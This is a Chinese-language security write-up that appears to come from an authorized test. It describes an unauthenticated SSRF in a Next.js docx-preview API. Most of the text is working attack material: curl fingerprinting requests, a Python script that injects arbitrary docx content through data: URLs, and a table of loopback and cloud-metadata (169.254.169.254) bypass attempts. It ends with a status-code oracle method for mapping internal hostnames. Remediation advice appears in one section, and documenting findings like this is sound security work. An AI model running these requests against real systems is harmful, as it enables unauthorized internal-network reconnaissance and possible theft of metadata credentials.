# 未授权 SSRF：POST /api/preview-docx（Next.js Serverless docx 预览）

## 0. 一句话
`POST /api/preview-docx` 匿名可用，服务端 fetch 任意 URL → JSZip/mammoth 转 HTML → 把转换结果**完整放在 JSON 的 `html` 字段回显**。并且 `data:` 协议被放行，攻击者无需自建外站即可注入任意 docx / 任意 zip 内容。对非 docx 响应虽无正文回显，但错误文案会带出目标 HTTP 状态码，可做内网主机/路由存在性 oracle（见 §10）。

## 1. 前置条件与适配面
- 目标是 Next.js App Router（或类似）站点，存在文档预览路由，典型路径：
  `/api/preview-docx`、`/api/preview`、`/api/convert`、`/api/docx-to-html`。
  发现方式：抓 `/_next/static/chunks/*.js.map`（生产 source map 常匿名下发）或前端 bundle 里 grep `preview`/`docx`/`url:`。
- 无认证：不需要 Cookie / Authorization / Referer / CSRF token。
- 服务端能出网（能访问公网 HTTP(S)），且通常也能访问其所在 VPC/内网的内部服务。
- 应用运行时与前置边缘（nginx/CDN）常为不同宿主，看响应头 `x-deployment-id` / `x-vercel-id` / `server` 即可区分。

## 2. 指纹 / 最小触发
```bash
curl -sS --noproxy '*' -i -X POST \
  -H 'Content-Type: application/json' \
  -d '{}' \
  https://<HOST>/api/preview-docx
```
命中：
```
HTTP/2 400
content-type: application/json

{"success":false,"error":"URL requerida"}
```
- 出现 `URL requerida` 说明参数名就是 `url`，接口存在且无鉴权门。
- 405/404 → 路由名不同或版本不同，回到前端 bundle 里重新找。
- 返回 SPA 首页 200 → 路由不存在（前端兜底）。
- 方法位：GET → 405（0B）；OPTIONS → 204 `Allow: OPTIONS, POST`（单一 POST handler）。

## 3. 公网取数验证（SSRF + 回显）
```bash
curl -sS --noproxy '*' -i -X POST \
  -H 'Content-Type: application/json' \
  -d '{"url":"https://calibre-ebook.com/downloads/demos/demo.docx"}' \
  https://<HOST>/api/preview-docx
```
实测回显：
```
HTTP/2 200
content-type: application/json
content-length: 32485

{"success":true,
 "html":"<p><a id=\"OLE_LINK1\"></a>...Demonstration of DOCX support in calibre...</p>",
 "messages":[{"type":"warning","message":"Unrecognised paragraph style: ..."}]}
```
判据：
- `success:true` **且** `html` 里出现远端文件正文 → 服务端确实代取了 URL 并解析，SSRF 与内容回读同时成立。
- `messages[]` 是解析告警数组，进一步旁证走了 mammoth。

## 4. 阴性对照（必须做）
```bash
-d '{"url":"http://zzq-nope-77.invalid/x.docx"}'
# HTTP/2 500
# {"success":false,"error":"fetch failed"}
```
- `fetch failed` = DNS/连接层失败；与「取到内容但 zip 解析错」的报错语义可区分，说明状态确实由目标 URL 决定，不是固定回包。

## 5. data: 协议 —— 免托管注入任意内容
`data:` URL 被放行，端到端解析并回显，说明可以把**任意可控 zip**（docx 本质是 zip）直接喂给 JSZip/mammoth。

现场生成最小 docx 并投递（无第三方依赖）：
```python
import base64, io, json, zipfile, urllib.request

MARK = "ZZQ_DATA_SCHEME_MARKER"

CT = '''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types">
  <Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/>
  <Default Extension="xml" ContentType="application/xml"/>
  <Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/>
</Types>'''

RELS = '''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships">
  <Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/>
</Relationships>'''

DOC = f'''<?xml version="1.0" encoding="UTF-8" standalone="yes"?>
<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main">
  <w:body><w:p><w:r><w:t>{MARK}</w:t></w:r></w:p></w:body>
</w:document>'''

buf = io.BytesIO()
with zipfile.ZipFile(buf, "w", zipfile.ZIP_DEFLATED) as z:
    z.writestr("[Content_Types].xml", CT)
    z.writestr("_rels/.rels", RELS)
    z.writestr("word/document.xml", DOC)
b64 = base64.b64encode(buf.getvalue()).decode()

payload = {"url": "data:application/vnd.openxmlformats-officedocument."
                  "wordprocessingml.document;base64," + b64}
req = urllib.request.Request(
    "https://<HOST>/api/preview-docx",
    data=json.dumps(payload).encode(),
    headers={"Content-Type": "application/json"},
)
print(urllib.request.urlopen(req, timeout=30).read().decode()[:500])
```
实测回显：
```
HTTP/2 200   75 bytes
{"success":true,"html":"<p>ZZQ_DATA_SCHEME_MARKER</p>","messages":[]}
```
判据：`html` 里出现自己埋的 MARKER = 任意内容注入成功。
意义：
- 不需要攻击者拥有公网服务器/域名，绕过「只能打自己可控 URL」的取证障碍；
- 任意 zip 进入 JSZip/mammoth 解析链 → zip bomb / 解析器异常（DoS）候选面；
- 也可用于投放特定结构文件去探测解析器行为（XXE 类解析器另说，mammoth 不解析外部实体）。

## 6. 边界（已实测，别重复踩）
| 输入 | 结果 | 结论 |
|---|---|---|
| `http://127.0.0.1:3000/`、`127.0.0.1`、`127.1`、`0x7f000001`、`[::1]`、十进制整数 IP | **403 text/html 520B**（nginx 默认页，无 `x-deployment-id`） | 被**前置边缘 WAF** 拦在应用之外，请求从未到达 Node 运行时 |
| `169.254.169.254`、`metadata.google.internal`、`instance-data` | 同上 403/520B | 云元数据面被边缘规则拦 |
| `127.0.0.1.nip.io`、host 做百分号编码、JSON 里用 `\u0031\u0032\u0037` 转义 | 同上 403/520B | 常见编码绕过同样被拦 |
| `local.test.me` / `lvh.me` / `vcap.me`（公网解析到 127.0.0.1） | 过 WAF，但返回 `fetch failed` | 运行时所在宿主对回环访问失败 |
| `file:///etc/passwd` | `fetch failed` | 只支持 http(s)/data |
| `gopher://` `dict://` `ftp://` | 不支持 | Node fetch 无这些协议 |
| 公网 http(s) 任意 URL | 200 + html 全文 | 公网可及 |
| **内部命名空间 hostname（如 `http://api.internal.<corp>/`）** | **500 `Error al obtener archivo: 404 Not Found`** | **可达内网，见 §10/§11** |

结论：IP 字面量与元数据路径被前置边缘拦死；但**内部 DNS 命名空间的 hostname 可以绕过 WAF 规则直达内网服务**，并可拿到状态码 oracle（finding 378 已证实）。遇到 403/520B 时不要判死 SSRF 本身——它只是说明边缘规则命中，应用层 fetch 能力在同一次的公网用例里已被证明。要升级内网访问优先换「目标内网真实使用的主机名」而不是 IP 字面量。

## 7. 失败时的常见原因
1. **本机代理污染**：挂 fake-ip/企业代理时拿到代理错误页，造成假 200 或假 403。所有 curl 加 `--noproxy '*'`，必要时 `--resolve` 直连边缘 IP。
2. **403 且响应体 ~520B、`<title>403 Forbidden</title>`、无 `x-deployment-id`**：边缘 WAF，不是应用拒绝，换输入写法或换协议头再试。
3. **400 `URL requerida`**：body 里字段名写错（必须 `url`）或没发 `Content-Type: application/json`。
4. **200 但 `html` 为空 / `messages` 里全是解析错误**：远端返回的不是 docx（比如 HTML 错误页），说明 URL 可达但内容不是目标格式。
5. **500 `fetch failed`**：DNS 不存在 / 连接被拒 / 超时，用它做阴性对照。
6. **404 或返回 SPA 首页**：该构建没有这个路由，从 `_next/static` 的 source map 重新确认真实路径。
7. **500 且 `error` 文案带状态码**（如 `Error al obtener archivo: 404 Not Found`）：不是本地故障，是**目标返回了该状态码**，属可用读数（见 §10）。

## 8. 风险面（写报告用）
- 服务端代发任意公网请求：可绕过依赖「出口 IP 白名单」的第三方 API（以目标出口身份取数），也可作为隐蔽通道。
- **内网侧：未授权盲 SSRF 可达仅内网解析的内部 API 命名空间，并以状态码作存在性/路由 oracle**（未授权访问内部服务的入口）。
- 内容处理原语：`data:` + 任意 zip → 任意构造的 docx/zip 进入 JSZip/mammoth，无第三方托管成本。
- 应用运行时与边缘 nginx 分属不同宿主，说明边缘防护不等于应用隔离；WAF 只拦 IP 字面量，不拦内部 hostname。

## 9. 修复建议
- 认证与授权：接口加会话校验，或至少限内部调用。
- URL 白名单：协议限 http/https，域名/IP 走 allowlist + 解析后二次校验（拒私网/回环/链路本地/元数据段）。
- 禁止 `data:`/`file:` 协议。
- 限制响应体大小与解析超时，防止 zip bomb。
- 出站侧策略：应用运行时所在 VPC 出口拒绝访问非白名单内网段，避免 SSRF 成为内网入口。

## 10. 内网侧升级：内部命名空间 hostname + 状态码 oracle（finding 378 实测）

### 10.1 原理
服务端 fetch 报错文案形如：
```
HTTP/2 500   67 bytes
{"success":false,"error":"Error al obtener archivo: 404 Not Found"}
```
- `fetch failed`（40B）= 本地 DNS 解析失败或 TCP 连接失败，没拿到 HTTP 响应；
- `Error al obtener archivo: <code> <reason>`（67B 左右）= **目标 URL 返回了 HTTP 响应**，服务端把状态码写进了错误串。

因此即使响应不是 docx、没有正文回显，也能用「错误文案差异」判定内网主机是否被解析、端口是否可连、路由是否存在（404 vs 200）。

### 10.2 请求
```bash
# 内网命中
curl -sS --noproxy '*' -i -X POST \
  -H 'Content-Type: application/json' \
  -d '{"url":"http://api.internal.production.<corp-domain>/"}' \
  https://<HOST>/api/preview-docx
# → HTTP/2 500 / 67B
# {"success":false,"error":"Error al obtener archivo: 404 Not Found"}   (×2, ~0.65s)
```

### 10.3 必做的两个阴性对照（否则结论不成立）
```bash
# 对照 A：同域下随机不存在的子域 → DNS 失败
-d '{"url":"http://zzq-nonexist-9404.internal.production.<corp-domain>/"}'
# → HTTP/2 500 / 40B  {"success":false,"error":"fetch failed"}

# 对照 B：把该 hostname 的 A 记录（RFC1918）用 sslip.io 直连 → 连接失败
-d '{"url":"http://10-30-12-250.sslip.io/"}'
# → HTTP/2 500 / 40B  {"success":false,"error":"fetch failed"}
# 其余 A 记录 10.30.17.23 / 10.30.44.59 同样 fetch failed
```

### 10.4 外部对照
```bash
curl -sS -m 6 -o /dev/null -w '%{http_code} %{time_total}\n' \
  http://api.internal.production.<corp-domain>/
# → 000 / 5.29s （Connection timed out）
```
该 hostname 在公网 DNS 上能解析到 RFC1918 地址，但外部不可达；只有目标侧内网能连上。

### 10.5 判据
三件事同时成立才认定「未授权内网 SSRF + 状态码 oracle」：
1. 内部 hostname → 返回带具体状态码的错误（如 404），重复 2 次稳定；
2. 同域随机子域 → `fetch failed`（排除通用/代理响应）；
3. 该主机原始私网 IP 直连 → `fetch failed`（排除「任意私网 IP 都回 404」的假象）。
再加外部 curl 不可达，即可证明是目标侧服务端在内网位置取回了状态码。

### 10.6 能拿到什么 / 拿不到什么
- 能：主机/主机名存在性（DNS 解析）、端口可连性（连接失败 vs 有响应）、路由存在性（404/401/403/200 差分）、内部服务技术栈指纹（状态行/错误文案）。
- 不能：读内网响应正文（非 docx 响应只回 JSZip 错误，缺 `html` 字段）；因此是**盲 SSRF / oracle 级**，不能直接拖数据。

## 11. 内网与绕过维度的实测负面清单（别重复踩）

### 11.1 重定向跟随不能绕过 WAF
| 输入 url | 结果 | 说明 |
|---|---|---|
| httpbin → httpbin.org/status/404 | 500/67B `404 Not Found` | 同 host 重定向被跟随 |
| httpbin → httpbin.org/status/500 | 500/79B `500 Internal Server Error` | 同上，跟随成立 |
| httpbin → www.iana.org | 500/67B `403 Forbidden` | 跨主机被目标侧拦（本机 node-UA 直连 iana=200，故 403 来自目标侧） |
| httpbin → calibre docx | 500/67B `403 Forbidden` | 同上 |
| httpbin → TEST-NET 192.0.2.1 | 500/67B `403 Forbidden` | 被拦 |
| httpbin → `*.invalid`（DNS 失败） | 500/67B `403 Forbidden` | 被拦 |
| httpbin → `169-254-169-254.sslip.io/` | 500/67B `403 Forbidden` | 被拦 |
| httpbin → 内部 getlenk hostname | 500/67B `403 Forbidden` | 被拦 |

结论：只有重定向目标仍是 httpbin.org 本体才真正被跟随，跨到其他主机一律被目标侧 403。**重定向跟随不能作为绕过 WAF 打 169.254/内网的手段。**

### 11.2 云元数据 / Lambda Runtime 不可达
```bash
-d '{"url":"http://169-254-169-254.sslip.io/"}'          # → 500/40B fetch failed
-d '{"url":"http://169-254-169-254.sslip.io/latest/meta-data/"}'  # → 403 520B nginx 页（WAF 拦路径 token）
-d '{"url":"http://localtest.me:9001/2018-06-01/runtime/invocation/next"}' # → 500/40B fetch failed
```
WAF 拦 IP 字面量 + `/latest/meta-data` 路径 token，纯 hostname 形式放行但该 host 无服务/不可连。IMDS 与 Lambda Runtime 均未取得。

### 11.3 前端 XSS 前置不成立
离线还原 27 个 source map：唯一 `preview-docx` 命中为 `src/components/files/docx-viewer.tsx`，其流程 `result.html` → `DOMPurify.sanitize(ALLOWED_TAGS 仅 p/h1-6/strong/b/em/i/u/br/ul/ol/li/table/thead/tbody/tr/th/td/span/div, ALLOWED_ATTR 仅 style/class)` → `dangerouslySetInnerHTML`。白名单剥离 `a/img/href/src/on*`，客户端阻断。API 原样返回 `<a id=...>`（未净化）只对非本组件的消费者有理论风险；服务端 route handler / mammoth / JSZip 源码在 map 中 0 命中，不可离线还原。